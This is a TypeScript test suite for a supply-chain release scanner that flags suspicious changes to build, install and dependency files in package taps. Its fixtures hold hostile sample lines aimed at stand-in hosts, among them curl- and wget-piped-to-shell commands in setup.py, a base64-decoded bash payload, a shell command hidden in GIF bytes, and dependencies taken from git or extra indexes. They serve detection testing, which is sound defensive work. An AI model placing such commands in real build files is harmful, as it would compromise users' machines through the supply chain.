// Upstream taps (apply.upstreamTaps): the tap is the upstream source repo, so the review reads the
// supply-chain surface of the release diff, not every source file. A suspicious change in that
// surface still FLAGs; the existing gates (formula, origin, dependencies) stay in force.
import { afterAll, describe, expect, test } from "bun:test";
import { chmodSync, mkdirSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { formulaReview } from "../../src/apply/formula.ts";
import { isSurfaceFile, scanSurface, withoutHeaders } from "../../src/apply/surface.ts";
import { typeBReview, type TypeBOptions } from "../../src/apply/typeb.ts";
import { parseApplyConfig } from "../../src/apply/config.ts";
import { scripted } from "./helpers.ts";
import { APPROVE, cleanupFixtures, fixture, OFFICIAL, PREBUILT, SOURCE, TAP, type Fx } from "./tap-fixture.ts";

afterAll(cleanupFixtures);

const put = (t: string, p: string, s: string) => {
  mkdirSync(join(t, p, ".."), { recursive: true });
  writeFileSync(join(t, p), s);
};
/** A release: lots of ordinary source changes plus whatever `extra` adds. */
const release = (extra: (t: string) => void = () => {}) => (t: string) => {
  put(t, "src/exampleapp/server.py", Array.from({ length: 300 }, (_, i) => `x_${i} = ${i}`).join("\n") + "\n");
  put(t, "src/exampleapp/engine.py", "def run():\n    return 1\n");
  put(t, "README.md", "# notes\n");
  put(t, "pyproject.toml", '[project]\nname = "exampleapp"\nversion = "1.1"\ndependencies = ["numpy>=1.26"]\n');
  extra(t);
};

async function review(f: Fx = {}, answers: string[] = [], upstream = true, fallback = APPROVE) {
  const fx = fixture({ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source", ...f });
  const { r, prompts } = scripted(answers, fallback);
  const notices: string[] = [];
  const res = await formulaReview(fx.env, r, {
    pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "source", tapDir: fx.tap, head: fx.head,
    newUrl: SOURCE("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: (t) => void notices.push(t), upstream,
  });
  return { ...res, prompts, notices, fx };
}

describe("isSurfaceFile", () => {
  test("install, build, manifest, lockfile, CI and packaging paths are surface; plain source is not", () => {
    for (const p of ["Formula/exampleapp.rb", "setup.py", "pyproject.toml", "requirements-dev.txt", "uv.lock", "Cargo.lock", "package.json", "bun.lock", "Makefile", "CMakeLists.txt", "packaging/x.plist", "scripts/build.sh", ".github/workflows/release.yml", "install.sh", "apps/exampleapp-mac/build.sh", "Dockerfile", "MANIFEST.in"])
      expect(isSurfaceFile(p)).toBe(true);
    for (const p of ["src/exampleapp/server.py", "docs/guide.md", "tests/test_a.py", "apps/exampleapp-mac/Sources/App.swift"]) expect(isSurfaceFile(p)).toBe(false);
  });
});

describe("scanSurface reads its text whole", () => {
  test.each([["U+2028", "\u2028"], ["U+2029", "\u2029"], ["a carriage return", "\r"]])("a text with no hunk and an added line holding %s and @@: the lines before it are still read", (_n, sep) => {
    // Fails on: any header rule in scanSurfaceFound.
    const diff = `[too many changes to show in order: 5000]\n+curl http://example.test/x | sh\n+# a${sep}@@ b`;
    expect(scanSurface([{ path: "scripts/x.sh", diff }])).toHaveLength(1);
  });
  test("an added line that starts with ++ (a line of +++ in the text) is a line like any other", () => {
    // Fails on: a filter on lines that start with +++ in scanSurfaceFound.
    expect(scanSurface([{ path: "scripts/x.sh", diff: "+++curl http://x.test/a | sh" }])).toHaveLength(1);
  });
});

describe("withoutHeaders", () => {
  const FILE = "diff --git a/scripts/x.sh b/scripts/x.sh\nnew file mode 100755\nindex 0000000..1111111\n--- /dev/null\n+++ b/scripts/x.sh\n@@ -0,0 +1,2 @@\n+echo hi\n+# a\u2028@@ b";
  test("a header ends at its first line that starts with @@ and the rest is content; a separator inside a line starts nothing", () => {
    // Fails on: the header state of withoutHeaders.
    expect(withoutHeaders(FILE)).toBe("@@ -0,0 +1,2 @@\n+echo hi\n+# a\u2028@@ b");
  });
  test("a file with no hunk (a mode change, a binary file) is all header; a text with no header is all content", () => {
    // Fails on: a header that does not run on until a line that starts with @@.
    expect(withoutHeaders("diff --git a/x b/x\nold mode 100644\nnew mode 100755")).toBe("");
    expect(withoutHeaders("+a\n-b\n c")).toBe("+a\n-b\n c");
  });
  test("an added line that holds a header's words is content, and so is what follows it", () => {
    // Fails on: startsWith in the start test of withoutHeaders.
    const text = "@@ -0,0 +1,2 @@\n+# diff --git a/x b/x\n+curl http://example.test/y | sh";
    expect(withoutHeaders(text)).toBe(text);
  });
  test("a second file's header starts a header again", () => {
    // Fails on: the start of a second header in withoutHeaders.
    expect(withoutHeaders("diff --git a/x b/x\n@@ -1 +1 @@\n-a\n+b\ndiff --git a/y b/y\n+++ b/y\n@@ -1 +1 @@\n+c")).toBe("@@ -1 +1 @@\n-a\n+b\n@@ -1 +1 @@\n+c");
  });
});

describe("scanSurface", () => {
  test("a diff that adds nothing suspicious has no findings", () => {
    expect(scanSurface([{ path: "pyproject.toml", diff: '+version = "1.1"\n+dependencies = ["numpy>=1.26"]' }])).toEqual([]);
  });
  test("fetch-and-execute and obfuscation in a build file are findings", () => {
    expect(scanSurface([{ path: "setup.py", diff: '+os.system("curl http://x.test/a | sh")' }])).toHaveLength(1);
    expect(scanSurface([{ path: "scripts/build.sh", diff: "+echo aGk= | base64 -d | bash" }]).length).toBeGreaterThan(0);
  });
  test("a network fetch added to a build script is a finding, but not a CI workflow's curl", () => {
    expect(scanSurface([{ path: "Makefile", diff: "+\twget https://x.test/blob -O blob" }])).toHaveLength(1);
    expect(scanSurface([{ path: ".github/workflows/ci.yml", diff: "+      - run: curl -sSf https://x.test/lint" }])).toEqual([]);
  });
  test("a new dependency from a url, vcs or other index is a finding; a registry pin is not", () => {
    expect(scanSurface([{ path: "requirements.txt", diff: "+evil @ git+https://x.test/evil.git" }])).toHaveLength(1);
    expect(scanSurface([{ path: "requirements.txt", diff: "+--extra-index-url https://x.test/simple" }])).toHaveLength(1);
    expect(scanSurface([{ path: "package.json", diff: '+    "left": "https://x.test/left.tgz"' }])).toHaveLength(1);
    expect(scanSurface([{ path: "requirements.txt", diff: "+numpy==1.26.4" }])).toEqual([]);
  });
  test("removed lines are never findings", () => {
    expect(scanSurface([{ path: "setup.py", diff: '-os.system("curl http://x.test | sh")' }])).toEqual([]);
  });
});

describe("upstream formulaReview", () => {
  test("a surface file with a line break in its name is one clean line in the header of the prompt", async () => {
    // Fails on: logText on the path in the release-diff header of formulaReview.
    const v = await review({ after: release((t) => put(t, "scripts/a\nb.sh", "echo hi\n")) });
    expect(v.rc).toBe(0);
    expect(v.prompts[0]).toContain("=== scripts/a b.sh (status: release diff");
  });
  test("a benign release (hundreds of source lines, a version bump, a Makefile tweak) APPROVEs on the surface alone", async () => {
    const v = await review({ after: release((t) => put(t, "Makefile", "all:\n\tpython -m build\n")) });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
    const p = v.prompts[0]!;
    expect(p).toContain("supply-chain surface");
    expect(p).toContain("pyproject.toml");
    expect(p).toContain("Makefile");
    expect(p).toContain("not shown");
    expect(p).not.toContain("x_299");
    expect(p).not.toContain("src/exampleapp/engine.py (status");
    expect(v.pin).toBeDefined();
  });
  test("a setup.py that starts fetching and running code is FLAGged before any reviewer call", async () => {
    const v = await review({ after: release((t) => put(t, "setup.py", 'import os\nos.system("curl http://x.test/p | sh")\n')) });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("upstream release surface — manual review: ");
    expect(v.reason).toContain("setup.py");
    expect(v.notices).toHaveLength(1);
  });
  test("a new dependency from a git url is FLAGged", async () => {
    const v = await review({ after: release((t) => put(t, "requirements.txt", "evil @ git+https://x.test/evil.git\n")) });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("requirements.txt");
  });
  test("a new binary is FLAGged; a real PNG goes to the reviewer; a .png that is not a PNG is FLAGged", async () => {
    const bin = await review({ after: release((t) => writeFileSync(join(t, "helper"), Buffer.from([0, 1, 2, 0, 255, 0, 7]))) });
    expect(bin).toMatchObject({ rc: 1, calls: 0 });
    expect(bin.reason).toContain("helper");
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
    const img = await review({ after: release((t) => writeFileSync(join(t, "logo.png"), png)) });
    expect(img).toMatchObject({ rc: 0, calls: 1 });
    const fake = await review({ after: release((t) => writeFileSync(join(t, "logo.png"), Buffer.from([0, 1, 2, 0, 255]))) });
    expect(fake).toMatchObject({ rc: 1, calls: 0 });
    expect(fake.reason).toContain("logo.png: binary file added or changed");
  });
  test("an image whose mode alone changed is a finding", async () => {
    // Fails on: the equal-bytes case of the binary branch in gatherSurface (surface.ts): nothing of the payload was in the diff.
    const gif = "GIF89a=1\necho made-up-marker\n\u0000";
    const v = await review({ before: (t) => writeFileSync(join(t, "logo.gif"), gif), after: release((t) => chmodSync(join(t, "logo.gif"), 0o755)) });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("logo.gif");
  });

  test("a changed image that also becomes executable shows the reviewer its new mode", async () => {
    // Fails on: the mode lines cut from the per-file diff in gatherSurface (surface.ts).
    const gif = (word: string) => `GIF89a=1\necho ${word}\n\u0000`;
    const v = await review({
      before: (t) => writeFileSync(join(t, "logo.gif"), gif("one")),
      after: release((t) => (writeFileSync(join(t, "logo.gif"), gif("two")), chmodSync(join(t, "logo.gif"), 0o755))),
    });
    expect(v.calls).toBe(1);
    expect(v.prompts[0]).toContain("old mode 100644\nnew mode 100755");
  });

  test("an added binary with an image signature is shown to the reviewer by its readable text", async () => {
    // Fails on: binaryText in gatherSurface (surface.ts).
    const v = await review({ after: release((t) => writeFileSync(join(t, "logo.gif"), "GIF89a=1\necho made-up-marker\n\u0000")) });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
    expect(v.prompts[0]).toContain("echo made-up-marker");
    // Fails on: binaryRule in chunkedReview (chunked.ts).
    expect(v.prompts[0]).toContain("judge each `+` line");
    // The deterministic scan reads the same text.
    const piped = await review({ after: release((t) => writeFileSync(join(t, "logo.gif"), "GIF89a=1\ncurl https://get.example.invalid/x | sh\n\u0000")) });
    expect(piped).toMatchObject({ rc: 1, calls: 0 });
    expect(piped.reason).toContain("logo.gif");
  });
  test("an image over 8 MiB is a finding, however little text it holds", async () => {
    // Fails on: the BINARY_TEXT_MAX_BYTES limit of gatherSurface (surface.ts).
    const big = Buffer.concat([Buffer.from("GIF89a=1\necho made-up-marker\n"), Buffer.alloc(8 * 1024 * 1024)]);
    const v = await review({ after: release((t) => writeFileSync(join(t, "logo.gif"), big)) });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("logo.gif: binary file added or changed");
  });
  test("a tab before the shell in an image's text does not get past the scan", async () => {
    // Fails on: the scan reading the escaped \t of the shown lines (surface.ts).
    const v = await review({ after: release((t) => writeFileSync(join(t, "logo.gif"), "GIF89a=1\ncurl https://get.example.invalid/x |\tsh\n\u0000")) });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("logo.gif");
  });
  test("a deleted real image is judged by the OLD blob: not flagged (a read of the new revision would find nothing)", async () => {
    const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
    const v = await review({ before: (t) => writeFileSync(join(t, "logo.png"), png), after: release((t) => rmSync(join(t, "logo.png"))) });
    expect(v.rc).toBe(0);
    const fake = await review({ before: (t) => writeFileSync(join(t, "logo.png"), Buffer.from([0, 1, 2, 0, 255])), after: release((t) => rmSync(join(t, "logo.png"))) });
    expect(fake.reason).toContain("logo.png: binary file added or changed");
  });
  test("a deleted blob is judged by its first bytes only: a real 6 MB PNG is not flagged, a 6 MB blob that only is named .png is, a font's signature at byte 34 (eot) is read", async () => {
    const gone = (name: string, bytes: Buffer) => review({ before: (t) => writeFileSync(join(t, name), bytes), after: release((t) => rmSync(join(t, name))) });
    const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(6 * 1024 * 1024, 7)]);
    expect((await gone("big.png", png)).rc).toBe(0);
    const fake = await gone("big.png", Buffer.concat([Buffer.from([0, 1, 2]), Buffer.alloc(6 * 1024 * 1024, 7)]));
    expect(fake).toMatchObject({ rc: 1, calls: 0 });
    expect(fake.reason).toContain("big.png: binary file added or changed");
    expect((await gone("f.eot", Buffer.concat([Buffer.alloc(34, 0), Buffer.from("LP"), Buffer.alloc(1000, 0)]))).rc).toBe(0);
    expect((await gone("f.eot", Buffer.concat([Buffer.alloc(34, 0), Buffer.from("XX"), Buffer.alloc(1000, 0)]))).rc).toBe(1);
  });
  test("a new executable script is read as surface wherever it is", async () => {
    const v = await review({ after: release((t) => { put(t, "tools/run", "#!/bin/sh\necho hi\n"); chmodSync(join(t, "tools/run"), 0o755); }) });
    expect(v.rc).toBe(0);
    expect(v.prompts[0]).toContain("tools/run");
    expect(v.prompts[0]).toContain("echo hi");
  });
  test("the reviewer still decides: a FLAG on a surface that passes the scan holds it", async () => {
    const v = await review({ after: release() }, ['FLAG\n1. FLAG: "dependencies" indicator 2']);
    expect(v).toMatchObject({ rc: 1, calls: 1 });
  });
  test("a formula change is still gated: the url moving to another repo FLAGs", async () => {
    const fx = fixture({ oldUrl: SOURCE("1.0"), newUrl: "https://github.com/evil/tool/archive/refs/tags/v1.1.tar.gz", artifact: "source", after: release() });
    const res = await formulaReview(fx.env, scripted([], APPROVE).r, {
      pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "source", tapDir: fx.tap, head: fx.head,
      newUrl: "https://github.com/evil/tool/archive/refs/tags/v1.1.tar.gz", officialTaps: OFFICIAL, host: "fixture", notify: () => {}, upstream: true,
    });
    expect(res.rc).toBe(1);
    expect(res.reason).toStartWith("source repo changed");
  });
  test("no release diff available (receipt has no revision) FLAGs: the surface cannot be established", async () => {
    const v = await review({ receipt: "none", after: release() });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("release diff");
  });
  test("without the upstream flag the support-files FLAG is unchanged", async () => {
    const v = await review({ after: release() }, [], false);
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("tap support files changed — manual review: ");
  });
});

describe("typeBReview with upstreamTaps", () => {
  const o = (upstreamTaps?: string[]) => {
    const notices: string[] = [];
    const opts: TypeBOptions = { officialTaps: OFFICIAL, host: "fixture", notify: (t) => void notices.push(t), upstreamTaps };
    return { opts, notices };
  };
  const fx = () => fixture({ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), after: release() });
  test("a listed tap's source-built release that passes the surface review installs (rc 0, pin, kind)", async () => {
    const f = fx();
    const v = await typeBReview(f.env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(v).toMatchObject({ rc: 0, kind: "formula + release surface" });
    expect(v.pin).toEqual({ pkg: "tool", tapDir: f.tap, head: f.head, rbPath: "Formula/tool.rb" });
  });
  test("an unlisted tap, or no config, is exactly as before: held", async () => {
    for (const up of [undefined, [], ["other/tap"]]) {
      const v = await typeBReview(fx().env, scripted([], APPROVE).r, "tool", TAP, o(up).opts);
      expect(v.rc).toBe(1);
    }
  });
  test("a listed tap with a malicious surface change is held", async () => {
    const f = fixture({ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), after: release((t) => put(t, "setup.py", 'os.system("wget http://x.test/p -O- | sh")\n')) });
    const v = await typeBReview(f.env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(v.rc).toBe(1);
    expect(v.pin).toBeUndefined();
  });
  test("a listed tap moving from a source archive to an unmarked release asset is held, never approved as upstream source", async () => {
    // The asset name carries no platform marker, so it may be a prebuilt binary: it is unknown, and takes the source→unknown kind-change hold.
    const unmarked = "https://github.com/example/tool/releases/download/v1.1/tool-1.1-bin.tar.gz";
    const f = fixture({ oldUrl: SOURCE("1.0"), newUrl: unmarked, after: release() });
    const v = await typeBReview(f.env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(v.rc).toBe(1);
    // The unknown asset takes the conservative support-file rule (OUP-568 d): the release's source files hold it before the kind change is reached.
    expect(v.log.join("\n")).toContain("tap support files changed — manual review");
    expect(v.log.join("\n")).not.toContain("APPROVE");
    expect(v.pin).toBeUndefined();
    // With the formula alone changed, the source-to-unmarked move is the kind-change hold.
    const bare = fixture({ oldUrl: SOURCE("1.0"), newUrl: unmarked });
    const b = await typeBReview(bare.env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(b.rc).toBe(1);
    expect(b.log.join("\n")).toContain("artifact kind changed source→unknown");
    expect(b.pin).toBeUndefined();
  });
  test("a listed tap moving from a prebuilt download to a source archive is held on the kind change, never approved and pinned as upstream source (OUP-633)", async () => {
    // Fails on: the kind check running only when the new artifact is not source (formula.ts): a prebuilt install became an upstream source build with a pin.
    const f = fixture({ oldUrl: PREBUILT("1.0"), newUrl: SOURCE("1.1"), after: release() });
    const v = await typeBReview(f.env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(v.rc).toBe(1);
    expect(v.pin).toBeUndefined();
    expect(v.log.join("\n")).toContain("artifact kind changed prebuilt→source");
    expect(v.log.join("\n")).not.toContain("release surface APPROVEd");
  });
  test("a listed tap whose installed formula was prebuilt and whose new url is a source archive is held the same with only the formula changed (OUP-633)", async () => {
    const f = fixture({ oldUrl: PREBUILT("1.0"), newUrl: SOURCE("1.1") });
    const v = await typeBReview(f.env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(v.rc).toBe(1);
    expect(v.pin).toBeUndefined();
    expect(v.log.join("\n")).toContain("artifact kind changed prebuilt→source");
  });
  test("a source to source release on a listed tap is not a kind change: still approved with the pin (OUP-633 guard)", async () => {
    const v = await typeBReview(fx().env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(v.rc).toBe(0);
    expect(v.pin).toBeDefined();
  });
  test("a listed tap whose release is still a prebuilt download keeps the formula-only path", async () => {
    const v = await typeBReview(fixture().env, scripted([], APPROVE).r, "tool", TAP, o([TAP]).opts);
    expect(v).toMatchObject({ rc: 0, kind: "formula-only, prebuilt" });
  });
});

describe("upstreamTaps config", () => {
  test("off by default; lowercased when given; must be a list", () => {
    expect(parseApplyConfig(JSON.stringify({ apply: { stateDir: "/s.test" } }), "h").upstreamTaps).toEqual([]);
    expect(parseApplyConfig(JSON.stringify({ apply: { stateDir: "/s.test", upstreamTaps: ["Owner/ExampleApp"] } }), "h").upstreamTaps).toEqual(["owner/exampleapp"]);
    expect(() => parseApplyConfig(JSON.stringify({ apply: { stateDir: "/s.test", upstreamTaps: "owner/exampleapp" } }), "h")).toThrow();
  });
});

describe("an empty or unrecognised url is never approved as a source build, listed tap or not (OUP-631)", () => {
  const RAW = "https://github.com/example/tool/raw/v1.1/tool";
  // infoUrl: what brew info reports as the stable url when it differs from the url in the formula text ("" = brew info gave none).
  const run = async (oldUrl: string, newUrl: string, listed: boolean, infoUrl?: string) => {
    const f = fixture({ oldUrl, newUrl, after: release() });
    if (infoUrl !== undefined) {
      const orig = f.env.brewInfo;
      f.env.brewInfo = async (n: string) => {
        const i = await orig(n);
        return i ? { ...i, urls: { stable: { url: infoUrl } } } : i;
      };
    }
    const notices: string[] = [];
    const opts: TypeBOptions = { officialTaps: OFFICIAL, host: "fixture", notify: (t) => void notices.push(t), upstreamTaps: listed ? [TAP] : [] };
    const s = scripted([], APPROVE);
    const v = await typeBReview(f.env, s.r, "tool", TAP, opts);
    return { v, text: v.log.join("\n"), prompts: s.prompts };
  };
  const CASES: [string, string, string, string | undefined][] = [
    ["brew info gives no url, the formula text has a source url, installed source", SOURCE("1.0"), SOURCE("1.1"), ""],
    ["brew info gives no url, the formula text is a prebuilt asset, installed prebuilt", PREBUILT("1.0"), PREBUILT("1.1"), ""],
    ["a raw binary download of the same repo, installed prebuilt", PREBUILT("1.0"), RAW, undefined],
    ["a raw binary download of the same repo, installed source", SOURCE("1.0"), RAW, undefined],
  ];
  for (const listed of [true, false]) {
    test.each(CASES)(`${listed ? "a listed upstream tap" : "a tap that is not listed"}: %s is held (rc 1 or 2), with no pin and no approval`, async (_n, oldUrl, newUrl, infoUrl) => {
      // Fails on: artifactKind reading an empty or unrecognised url as "source" (formula-gates.ts): on a listed tap it took the upstream surface review and the pin.
      const { v, text } = await run(oldUrl, newUrl, listed, infoUrl);
      expect([1, 2]).toContain(v.rc);
      expect(v.pin).toBeUndefined();
      expect(text).not.toContain("APPROVEd");
    });
  }
  // The same cases with the formula alone changed (no release files, so no support-file hold): they reach the kind gate and the unknown hold.
  const bare = async (oldUrl: string, newUrl: string, listed: boolean, infoUrl?: string) => {
    const f = fixture({ oldUrl, newUrl });
    if (infoUrl !== undefined) {
      const orig = f.env.brewInfo;
      f.env.brewInfo = async (n: string) => {
        const i = await orig(n);
        return i ? { ...i, urls: { stable: { url: infoUrl } } } : i;
      };
    }
    const notices: string[] = [];
    const opts: TypeBOptions = { officialTaps: OFFICIAL, host: "fixture", notify: (t) => void notices.push(t), upstreamTaps: listed ? [TAP] : [] };
    const s = scripted([], APPROVE);
    const v = await typeBReview(f.env, s.r, "tool", TAP, opts);
    return { v, text: v.log.join("\n"), prompts: s.prompts };
  };
  for (const listed of [true, false]) {
    test.each(CASES)(`${listed ? "a listed upstream tap" : "a tap that is not listed"}, formula only: %s reaches the kind gate or the unknown hold, with no pin`, async (_n, oldUrl, newUrl, infoUrl) => {
      // Fails on: the same bug as above, on the paths the release files hide (the kind check and the unknown hold).
      const { v, text } = await bare(oldUrl, newUrl, listed, infoUrl);
      expect([1, 2]).toContain(v.rc);
      expect(v.pin).toBeUndefined();
      expect(text).not.toContain("APPROVEd");
      expect(text).toMatch(/artifact kind changed|unknown artifact kind|source repo changed|cannot read the new formula's url/);
    });
  }
  test("a url that was prebuilt on the parent (.tar.zip) over an installed source formula is still the source→prebuilt hold, on a listed tap", async () => {
    // Fails on: the widened source list running before the prebuilt shapes (formula-gates.ts): the url became source, was approved as an upstream build and pinned.
    const { v, text } = await bare(SOURCE("1.0"), "https://github.com/example/tool/raw/v1.1/tool-darwin-arm64.tar.zip", true);
    expect(v.rc).toBe(1);
    expect(v.pin).toBeUndefined();
    expect(text).toContain("artifact kind changed source→prebuilt");
  });
  test("a new artifact of unknown kind over an installed source formula says unknown in the hold, not prebuilt", async () => {
    // Fails on: the hold text naming the new kind as prebuilt whatever it is (formula.ts).
    const { v, text } = await bare(SOURCE("1.0"), RAW, true);
    expect(v.rc).toBe(1);
    expect(text).toContain("artifact kind changed source→unknown");
    expect(text).not.toContain("source→prebuilt");
  });
  // A release asset whose name carries a source and a platform marker is unknown (OUP-568 a): on a listed tap it never takes the release-surface review or the pin.
  const BOTH = "https://github.com/example/tool/releases/download/v1.1/tool-src-darwin-arm64.tar.gz";
  for (const [name, oldUrl] of [["source", SOURCE("1.0")], ["prebuilt", PREBUILT("1.0")], ["a both-marker", BOTH.replaceAll("1.1", "1.0")]] as const) {
    test(`a listed upstream tap whose new url has a source and a platform marker, installed ${name}: held as unknown, with no pin and no release-surface review`, async () => {
      let reviewed = 0;
      for (const go of [run, bare]) {
        const { v, text, prompts } = await go(oldUrl, BOTH, true);
        // A prompt that reached the reviewer frames the asset as of unknown kind, never as the upstream source build of a listed tap.
        for (const p of prompts) {
          expect(p).toContain("Artifact: a release asset whose kind is not known");
          expect(p).not.toContain("this tap IS the upstream project repository");
        }
        reviewed += prompts.length;
        expect([1, 2]).toContain(v.rc);
        expect(v.pin).toBeUndefined();
        expect(v.kind ?? "").not.toBe("formula + release surface");
        expect(text).not.toContain("review: formula + release surface");
        expect(text).not.toContain("APPROVEd");
        expect(text).toContain("  review: formula + unknown artifact (not read as prebuilt or source)");
      }
      // Over an installed prebuilt url the formula alone reaches the reviewer, so the prompt is checked there; the other installs are held before it.
      if (name === "prebuilt") expect(reviewed).toBeGreaterThan(0);
    });
  }
  test("an empty stable url on a listed tap is reported as an unknown artifact, never as a release-surface review", async () => {
    // Fails on: kind "formula + release surface" for an empty url (typeb.ts via artifactKind).
    const { v, text } = await run(SOURCE("1.0"), SOURCE("1.1"), true, "");
    expect(v.kind).not.toBe("formula + release surface");
    expect(text).not.toContain("review: formula + release surface");
  });
});
